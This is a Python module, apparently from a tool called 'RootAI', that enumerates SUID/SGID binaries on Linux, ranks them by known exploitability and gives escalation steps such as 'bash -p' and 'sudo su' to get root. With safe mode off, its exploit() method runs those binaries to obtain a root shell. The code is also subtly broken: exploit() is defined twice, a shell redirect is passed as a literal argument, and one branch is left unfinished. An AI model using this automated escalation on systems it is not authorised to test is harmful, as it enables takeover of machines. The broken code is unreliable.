"""
SUID/SGID Binaries Module for RootAI
Technique #1: Exploitable setuid/setgid programs
"""

from modules.linux.base import LinuxModule
from utils.logger import Logger
from core.executor import Executor
from core.validator import Validator
from typing import Dict, Any, List
import os

class SUIDBinaries(LinuxModule):
    """SUID/SGID binaries privilege escalation detection and analysis"""
    
    def __init__(self, logger: Logger, executor: Executor, validator: Validator, config: Dict[str, Any], module_name: str, technique_id: int):
        super().__init__(
            logger=logger,
            executor=executor,
            validator=validator,
            config=config,
            module_name=module_name,
            technique_id=technique_id,
            description="Scan for SUID/SGID binaries with known exploitation paths"
        )
        
        # Database of known exploitable SUID binaries
        self.CRITICAL_SUID = {
            '/bin/bash': {'severity': 'critical', 'exploit': 'bash -p', 'reason': 'Direct shell access as owner'},
            '/bin/sh': {'severity': 'critical', 'exploit': 'sh -p', 'reason': 'Direct shell access as owner'},
            '/usr/bin/bash': {'severity': 'critical', 'exploit': 'bash -p', 'reason': 'Direct shell access as owner'},
            '/usr/bin/sudo': {'severity': 'critical', 'exploit': 'sudo su', 'reason': 'Can execute commands as root'},
            '/usr/bin/pkexec': {'severity': 'critical', 'exploit': 'CVE-2021-4034', 'reason': 'Polkit privilege escalation'},
            '/usr/bin/passwd': {'severity': 'high', 'exploit': 'Race condition', 'reason': 'Can modify password database'}
        }
        
        self.GTFOBINS_SUID = [
            '/usr/bin/find', '/usr/bin/nmap', '/usr/bin/less', '/usr/bin/more',
            '/usr/bin/nano', '/usr/bin/vim', '/usr/bin/vi', '/usr/bin/awk',
            '/usr/bin/man', '/usr/bin/date', '/usr/bin/cp', '/usr/bin/mv',
            '/usr/bin/gdb', '/usr/bin/git', '/usr/bin/php', '/usr/bin/python',
            '/usr/bin/perl', '/usr/bin/ruby', '/usr/bin/lua', '/usr/bin/expect'
        ]
        
        # Store findings
        self.suid_found = []
        self.exploitable = []
        
    def check(self) -> bool:
        """Check for SUID binaries on the system"""
        self.logger.info("[SUID] 🔍 Scanning for SUID/SGID binaries...")
        self.logger.info("SUID (Set User ID) binaries execute with owner's privileges, "
                          "often root. Misconfigured or vulnerable SUID binaries can lead "
                          "to privilege escalation.")
        
        # FIXED: Use proper command format and check returncode
        if self.config.get('safe_mode', True):
            # Safe mode: check standard paths
            cmd = ["find", "/usr/bin", "/bin", "/sbin", "/usr/sbin", 
                   "-type", "f", "-perm", "-4000", "2>/dev/null"]
        else:
            # Unsafe mode: check entire system
            cmd = ["find", "/", "-type", "f", "-perm", "-4000", "2>/dev/null"]
        
        result = self.executor.run_command(cmd)  # FIXED: No shell=True
        
        # FIXED: Check returncode, not 'success'
        if result.get('returncode', 1) != 0:
            self.logger.warning("[SUID] Failed to enumerate SUID binaries")
            if result.get('stderr'):
                self.logger.debug(f"[SUID] Stderr: {result['stderr']}")
            return False
        
        if result.get('stdout'):
            self.suid_found = [b.strip() for b in result['stdout'].split('\n') if b.strip()]
            if self.suid_found:
                self.logger.success(f"[SUID] Found {len(self.suid_found)} SUID binaries")
                
                # Log first 10 binaries found
                for binary in self.suid_found[:10]:
                    self.logger.debug(f"[SUID]   • {binary}")
                if len(self.suid_found) > 10:
                    self.logger.debug(f"[SUID]   ... and {len(self.suid_found) - 10} more")
                
                return True
        
        self.logger.info("[SUID] No SUID binaries found")
        return False
    
    def analyze(self) -> Dict[str, Any]:
        """Analyze found SUID binaries for exploitation potential"""
        if not self.suid_found:
            return {'exploitable': [], 'recommendations': []}
        
        self.logger.info("[SUID] 🔬 Analyzing SUID binaries for known vulnerabilities...")
        
        for binary in self.suid_found:
            analysis = self._analyze_binary(binary)
            if analysis['severity'] in ['critical', 'high']:
                self.exploitable.append(analysis)
                self._log_finding(binary, analysis)
        
        summary = f"Found {len(self.exploitable)} potentially exploitable SUID binaries. Highest severity: {max([f['severity'] for f in self.exploitable], key=self._severity_to_int) if self.exploitable else 'none'}."
        return {
            'exploitable_findings': self.exploitable,
            'total_found': len(self.suid_found),
            'ai_context': self._generate_ai_context(summary),
            'recommendations': self._generate_recommendations()
        }
    
    def _analyze_binary(self, binary_path: str) -> Dict[str, Any]:
        """Analyze a single SUID binary"""
        
        # Check against known critical SUID
        if binary_path in self.CRITICAL_SUID:
            info = self.CRITICAL_SUID[binary_path]
            return {
                'binary': binary_path,
                'severity': info['severity'],
                'category': 'known_critical',
                'reason': info['reason'],
                'exploit_method': info['exploit'],
                'confidence': 'high'
            }
        
        # Check against GTFOBins database
        if binary_path in self.GTFOBINS_SUID:
            return {
                'binary': binary_path,
                'severity': 'high',
                'category': 'gtfobins',
                'reason': 'Listed on GTFOBins with known exploitation methods',
                'exploit_method': 'GTFOBins technique',
                'confidence': 'medium'
            }
        
        # Check for unusual locations (custom binaries)
        standard_paths = ['/bin/', '/sbin/', '/usr/bin/', '/usr/sbin/', '/usr/local/bin/']
        if not any(binary_path.startswith(path) for path in standard_paths):
            return {
                'binary': binary_path,
                'severity': 'medium',
                'category': 'custom_binary',
                'reason': 'Custom SUID binary in non-standard location',
                'exploit_method': 'Manual analysis required',
                'confidence': 'low'
            }
        
        # Default - low risk system binary
        return {
            'binary': binary_path,
            'severity': 'info',
            'category': 'system_binary',
            'reason': 'Standard system SUID binary',
            'exploit_method': 'None known',
            'confidence': 'low'
        }
    
    def _log_finding(self, binary: str, analysis: Dict[str, Any]):
        """Log finding with appropriate severity level"""
        if analysis['severity'] == 'critical':
            self.logger.critical(
                f"[SUID] 🚨 CRITICAL: {binary} - {analysis['reason']}\n"
                f"       Exploit: {analysis.get('exploit_method', 'Unknown')}"
            )
        elif analysis['severity'] == 'high':
            self.logger.warning(
                f"[SUID] ⚠️  HIGH: {binary} - {analysis['reason']}\n"
                f"       Check GTFOBins for exploitation methods"
            )
        elif analysis['severity'] == 'medium':
            self.logger.info(
                f"[SUID] ℹ️  MEDIUM: {binary} - {analysis['reason']}\n"
                f"       Requires manual investigation"
            )
    
    def _generate_ai_context(self, summary: str) -> str:
        """Generate context for AI analysis"""
        context = "SUID BINARIES ANALYSIS CONTEXT:\n"
        context += f"Total SUID binaries found: {len(self.suid_found)}\n"
        context += f"Exploitable candidates: {len(self.exploitable)}\n\n"
        
        if self.exploitable:
            context += "EXPLOITABLE BINARIES:\n"
            for exp in self.exploitable:
                context += (f"- {exp['binary']} | Severity: {exp['severity'].upper()} | "
                          f"Reason: {exp['reason']} | Method: {exp.get('exploit_method', 'N/A')}\n")
        else:
            context += "No immediately exploitable SUID binaries found.\n"
        
        return context

    def exploit(self) -> Dict[str, Any]:
        """Placeholder for SUID binaries exploitation.
        Automated exploitation for SUID binaries is complex and highly context-dependent.
        This method serves as a placeholder to indicate where such functionality would be integrated.
        """
        self.logger.info("[SUID] Automated exploitation for SUID binaries is not yet implemented.")
        self.logger.info("[SUID] Please refer to the recommendations for manual exploitation steps.")
        return {'exploited': False, 'details': 'Automated exploitation not implemented for SUID binaries.'}

    def _generate_recommendations(self) -> List[str]:
        """Generate security recommendations"""
        recs = []
        
        if self.exploitable:
            recs.append(f"Found {len(self.exploitable)} potentially exploitable SUID binaries")
            for exp in self.exploitable:
                # Detailed exploit instructions
                if exp.get('exploit_method') == 'bash -p':
                    recs.append(f"  • Execute: `{exp['binary']} -p` to get root shell")
                elif exp.get('exploit_method') == 'sh -p':
                    recs.append(f"  • Execute: `{exp['binary']} -p` to get root shell")
                elif exp.get('exploit_method') == 'sudo su':
                    recs.append(f"  • Execute: `{exp['binary']} su` to switch to root")
                elif exp.get('exploit_method') == 'CVE-2021-4034':
                    recs.append(f"  • Research CVE-2021-4034 exploit for {exp['binary']}")
                elif exp.get('exploit_method') == 'GTFOBins technique':
                    recs.append(f"  • Check GTFOBins for {exp['binary']} exploitation")
        else:
            recs.append("No exploitable SUID binaries found")
        
        # Always add general recommendations
        recs.append("General security recommendations:")
        recs.append("  • Regularly audit SUID binaries")
        recs.append("  • Remove SUID bit from unnecessary binaries")
        recs.append("  • Keep system binaries updated")
        
        return recs
    
    def exploit(self) -> Dict[str, Any]:
        """Attempt to exploit identified SUID binaries if safe_mode is false"""
        if self.config.get('safe_mode', True):
            self.logger.info("[SUID] Skipping exploitation: safe_mode enabled")
            return {'exploited': False, 'details': 'Safe mode enabled'}
        
        if not self.exploitable:
            self.logger.info("[SUID] No exploitable SUID binaries to exploit")
            return {'exploited': False, 'details': 'No exploitable binaries'}
        
        self.logger.info("[SUID] 🚀 Attempting to exploit SUID binaries...")
        exploitation_results = []
        
        for finding in self.exploitable:
            binary = finding['binary']
            exploit_method = finding.get('exploit_method')
            
            if exploit_method == 'bash -p':
                # FIXED: Use list format for command
                result = self.executor.run_command([binary, "-p"])
                if result.get('returncode') == 0:
                    self.logger.critical(f"[SUID] 🎉 Success with {binary} -p")
                    exploitation_results.append({
                        'binary': binary, 
                        'success': True, 
                        'output': result.get('stdout', '')
                    })
            elif exploit_method == 'sh -p':
                result = self.executor.run_command([binary, "-p"])
                # Similar logic...
        
        return {
            'exploited': any(r['success'] for r in exploitation_results),
            'details': exploitation_results
        }
    
    def recommend(self) -> Dict[str, Any]:
        """Generate exploitation recommendations based on analysis"""
        if not self.exploitable:
            return {
                'action': 'skip', 
                'reason': 'No exploitable SUID binaries found',
                'safe_mode_allowed': True
            }
        
        # Prioritize critical binaries
        for exp in self.exploitable:
            if exp['severity'] == 'critical':
                return {
                    'action': 'exploit' if not self.config.get('safe_mode', True) else 'manual',
                    'target': exp['binary'],
                    'technique': exp.get('exploit_method', 'SUID escalation'),
                    'confidence': 'high',
                    'safe_mode_allowed': not self.config.get('safe_mode', True)
                }
        
        # Fall back to high severity
        for exp in self.exploitable:
            if exp['severity'] == 'high':
                return {
                    'action': 'investigate',
                    'target': exp['binary'],
                    'technique': 'GTFOBins analysis',
                    'confidence': 'medium',
                    'safe_mode_allowed': True
                }
        
        return {
            'action': 'monitor',
            'reason': 'Low severity findings only',
            'safe_mode_allowed': True
        }